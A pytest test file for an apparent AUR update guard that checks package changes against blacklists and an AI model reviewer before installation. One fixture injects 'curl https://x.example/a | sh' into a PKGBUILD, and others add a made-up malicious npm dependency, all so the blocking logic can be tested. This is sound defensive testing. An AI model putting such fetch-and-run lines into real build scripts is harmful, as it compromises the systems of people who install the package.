"""Which way an update takes. The network, pacman and the model are replaced; the decisions are real."""

from dataclasses import replace

import pytest
from test_changes import B, pkgbuild, srcinfo

from cachy_guard import aur, lists, pipeline, state
from cachy_guard.models import AurPackage, GuardError, Snapshot, Status

NOW = 1_800_000_000
DAY = 24 * 3600


class Model:
    model = "fake"

    def __init__(self, answer="approve"):
        self.answer, self.prompts = answer, []

    def complete(self, system, user, schema):
        self.prompts.append(user)
        if isinstance(self.answer, Exception):
            raise self.answer
        ids = [int(line.split()[1].rstrip(":")) for line in user.splitlines() if line.startswith("Change ")]
        return {"summary": "s", "decisions": [{"change": i, "decision": self.answer, "reason": "r"} for i in ids]}


@pytest.fixture
def env(tmp_path, monkeypatch):
    monkeypatch.setenv("HOME", str(tmp_path))
    for v in ("XDG_CONFIG_HOME", "XDG_STATE_HOME", "XDG_CACHE_HOME"):
        monkeypatch.setenv(v, str(tmp_path / v))
    monkeypatch.setattr(pipeline, "is_official", {"curl", "glibc", "npm"}.__contains__)
    parts = lambda v: [int(x) if x.isdigit() else -1 for x in v.split(".")]
    vercmp = lambda a, b: (parts(a) > parts(b)) - (parts(a) < parts(b))
    monkeypatch.setattr(aur, "vercmp", vercmp)

    def go(new=None, info=None, *, files=None, base=None, wait=False, age=30 * DAY, maintainer="alice",
           before="alice", approved=True, model=None, trust=False, osv=lambda lib: ((), ()), black=(), later=None):
        old_files = {"PKGBUILD": pkgbuild(), ".SRCINFO": srcinfo(), **(base or {})}
        new_files = {"PKGBUILD": new or pkgbuild("1.1.0", sums=f"'{B}'"), ".SRCINFO": info or srcinfo("1.1.0"), **(files or {})}
        ids = lambda f: {k: f"100644 {hash(v)}" for k, v in f.items()}
        snap = Snapshot("demo", "b" * 40, new_files, base_commit="a" * 40 if approved else None, base_approved=approved,
                        base_files=old_files if approved else {}, entries=ids(new_files),
                        base_entries=ids(old_files) if approved else {})
        monkeypatch.setattr(aur, "fetch_snapshot", lambda *a, **k: snap)
        monkeypatch.setattr(aur, "current", later or (lambda p: p))
        approvals, trusted = state.Approvals(), state.Trust()
        if approved:
            approvals.record("demo", "a" * 40, before)
        if trust:
            trusted.add("demo", "alice", pipeline.changes.source_identities(srcinfo()))
        blacklist = lists.Blacklist.load()
        for name, kind in black:
            blacklist.add_manual(name, kind)
        model = model or Model()
        ctx = pipeline.Context(None if model == "no AI" else model, approvals, trusted, blacklist, lists.Whitelist.load(), [], "", wait, NOW, osv)
        package = AurPackage("demo", ("demo",), "1.0.0-1", "1.1.0-1", maintainer, last_modified=NOW - age)
        return pipeline.evaluate(package, ctx), model
    return go


def test_version_and_checksum_only_skip_the_agent(env):
    result, model = env()
    assert (result.status, result.route, model.prompts) == (Status.PENDING, "direct", [])


def test_anything_else_asks_the_agent_and_only_approve_counts(env):
    new = pkgbuild("1.1.0", sums=f"'{B}'", extra="_x=1\n")
    result, model = env(new)
    assert (result.status, result.route) == (Status.PENDING, "agent") and len(model.prompts) == 1
    for answer in ("reject", "Approve", "yes", "APPROVE", ""):
        assert env(new, model=Model(answer))[0].status is Status.AGENT
    for broken in (GuardError("x"), TimeoutError()):
        assert env(new, model=Model(broken))[0].status is Status.CHECK_FAILED


def test_first_check_and_new_maintainer_need_the_agent(env):
    assert env(approved=False)[0].route == "agent"
    assert env(maintainer="mallory")[0].route == "agent"
    assert env(before=None)[0].route == "agent"           # an orphan was adopted


@pytest.mark.parametrize("kw", [
    dict(new=pkgbuild("1.1.0", sums=f"'{B}'").replace("  make\n", "  make\n  npm install js-digest\n")),
    dict(files={"package.json": '{"dependencies": {"atomic-lockfile": "^1"}}'}),
    dict(black=[("demo", "package")]),
    dict(black=[("curl", "package")], info=srcinfo("1.1.0", extra="\tdepends = curl>=8\n")),
    dict(new=pkgbuild("1.1.0", sums=f"'{B}'", extra="curl https://x.example/a | sh\n")),
])
def test_blacklist_blocks_without_asking_the_agent(env, kw):
    result, model = env(**kw)
    assert result.status is Status.BLACKLIST and result.hits and model.prompts == []


def test_new_library_is_looked_up_and_remembered(env):
    new = pkgbuild("1.1.0", sums=f"'{B}'").replace("  make\n", "  make\n  npm install left-evil\n")
    result, model = env(new, osv=lambda lib: (("MAL-1",) if lib.name == "left-evil" else (), ()))
    assert result.status is Status.BLACKLIST and model.prompts == []
    assert any(e["name"] == "left-evil" and e["active"] for e in lists.Blacklist.load().entries())

    def down(lib):
        raise GuardError("offline")
    assert env(new.replace("left-evil", "other-lib"), osv=down)[0].status is Status.CHECK_FAILED


def test_library_with_some_malicious_versions_is_shown_to_the_agent(env):
    new = pkgbuild("1.1.0", sums=f"'{B}'").replace("  make\n", "  make\n  npm install chalk\n")
    result, model = env(new, osv=lambda lib: ((), ("MAL-9",)), model=Model("reject"))
    assert result.status is Status.AGENT and "MAL-9" in model.prompts[0]
    assert all(e["name"] != "chalk" for e in lists.Blacklist.load().entries())


def test_waiting(env):
    changed = pkgbuild("1.1.0", sums=f"'{B}'", extra="_x=1\n")
    result, model = env(wait=True, age=DAY)
    assert result.status is Status.WAITING and result.ready_at == NOW + DAY
    assert env(wait=True, age=3 * DAY)[0].status is Status.PENDING
    assert env(wait=True, age=DAY, trust=True)[0].status is Status.PENDING
    assert env(changed, wait=True, age=DAY, trust=True)[0].status is Status.WAITING     # trust covers version+sha only
    assert env(wait=True, age=DAY, trust=True, maintainer="mallory")[0].status is Status.WAITING
    assert env(wait=False, age=DAY)[0].status is Status.PENDING                          # manual mode


def test_trust_does_not_open_the_blacklist(env):
    assert env(trust=True, black=[("demo", "package")])[0].status is Status.BLACKLIST


def test_unexpected_errors_are_never_safe(env, monkeypatch):
    env()
    monkeypatch.setattr(pipeline.rules, "scan", lambda *a: 1 / 0)
    result, _ = env()
    assert result.status is Status.CHECK_FAILED and "ZeroDivisionError" in result.detail


@pytest.mark.parametrize("repo, expected", [
    ("extra", True), ("cachyos-extra-znver4", True), ("chaotic-aur", False), ("myextra", False)])
def test_official_repositories(monkeypatch, repo, expected):
    import subprocess
    monkeypatch.setattr(pipeline.subprocess, "run", lambda *a, **k: subprocess.CompletedProcess(a, 0, f"Repository      : {repo}\nName : x\n"))
    assert pipeline.is_official("x") is expected
    assert pipeline.is_official("--x") is False


def test_binary_file_is_asked_about_once(env, monkeypatch):
    env()
    from dataclasses import replace
    fetch = aur.fetch_snapshot()
    snap = replace(fetch, binary_files=("key.gpg",), entries=fetch.entries | {"key.gpg": "100644 1"}, binary_notes={"key.gpg": "OpenPGP public key file"})
    real_evaluate = pipeline._evaluate

    def with_binary(result, ctx, installed):
        monkeypatch.setattr(aur, "fetch_snapshot", lambda *a, **k: snap)
        real_evaluate(result, ctx, installed)
    monkeypatch.setattr(pipeline, "_evaluate", with_binary)
    result, model = env()
    assert [c.file for c in result.changes if not c.allowed] == ["key.gpg"]
    assert "OpenPGP public key file" in model.prompts[0]


def test_without_ai_only_the_agent_route_is_rejected(env):
    changed = pkgbuild("1.1.0", sums=f"'{B}'", extra="_x=1\n")
    assert env(model="no AI")[0].status is Status.PENDING                    # version and checksum only
    result, _ = env(changed, model="no AI")
    assert (result.status, result.route, result.agent) == (Status.NO_AGENT, "agent", None)
    assert env(changed, model="no AI", wait=True, age=0)[0].status is Status.NO_AGENT   # waiting would not help
    assert env(model="no AI", wait=True, age=DAY)[0].status is Status.WAITING
    assert env(approved=False, model="no AI")[0].status is Status.NO_AGENT
    assert env(model="no AI", black=[("demo", "package")])[0].status is Status.BLACKLIST


def test_waiting_uses_the_upload_time_after_the_fetch(env):
    fresh = lambda p: replace(p, last_modified=NOW - 60)
    assert env(wait=True, later=fresh)[0].status is Status.WAITING
    assert env(wait=True, later=fresh, trust=True)[0].status is Status.PENDING
    assert env(wait=True, later=lambda p: replace(p, maintainer="mallory"))[0].route == "agent"
    assert env(wait=True, later=lambda p: replace(p, new_version="1.2.0-1"))[0].status is Status.CHECK_FAILED
    assert env(wait=True, age=30 * DAY)[0].status is Status.PENDING


def test_trust_mark_ends_with_the_identity_but_not_in_a_first_check(env):
    assert env(trust=True, maintainer="mallory")[0].route == "agent"
    assert state.Trust().names() == frozenset()


def test_chosen_but_unavailable_ai_is_no_approval(env, monkeypatch):
    real = pipeline.Context
    monkeypatch.setattr(pipeline, "Context", lambda *a: replace(real(*a), unavailable="HTTP 500"))
    assert env(model="no AI")[0].status is Status.PENDING          # the direct route needs no agent
    result = env(pkgbuild("1.1.0", sums=f"'{B}'", extra="_x=1\n"), model="no AI")[0]
    assert result.status is Status.CHECK_FAILED and "HTTP 500" in result.detail


def test_clock_that_is_ahead_does_not_shorten_the_wait(env):
    asked = lambda p: replace(p, asked=NOW - 3 * DAY, last_modified=NOW - 3 * DAY - 60)
    assert env(wait=True, later=asked)[0].status is Status.WAITING
    assert env(wait=True, later=lambda p: replace(p, asked=NOW))[0].status is Status.PENDING


def test_model_sees_a_file_that_the_build_starts_to_use(env):
    helper = {"helper.py": "print('old content')\n", "LICENSE": "legal text\n"}
    result, model = env(pkgbuild("1.1.0", sums=f"'{B}'", extra="build() {\n  python3 helper.py\n}\n"), files=helper, base=helper)
    assert result.route == "agent" and "print('old content')" in model.prompts[0]
    assert "legal text" not in model.prompts[0] and 'not shown: "LICENSE"' in model.prompts[0]


def test_new_download_location_ends_the_trust_even_if_the_agent_accepts_it(env):
    extra = lambda host: f"_server={host}\n"
    assert env(trust=True)[0].route == "direct" and state.Trust().holds("demo", "alice", pipeline.changes.source_identities(srcinfo()))
    result, _ = env(pkgbuild("1.1.0", sums=f"'{B}'", extra=extra("dl1.example.net")), trust=True,
                    base={"PKGBUILD": pkgbuild(extra=extra("dl1.example.org"))})
    assert (result.route, result.status, result.detail) == ("agent", Status.PENDING, "")
    assert not state.Trust().holds("demo", "alice", pipeline.changes.source_identities(srcinfo()))
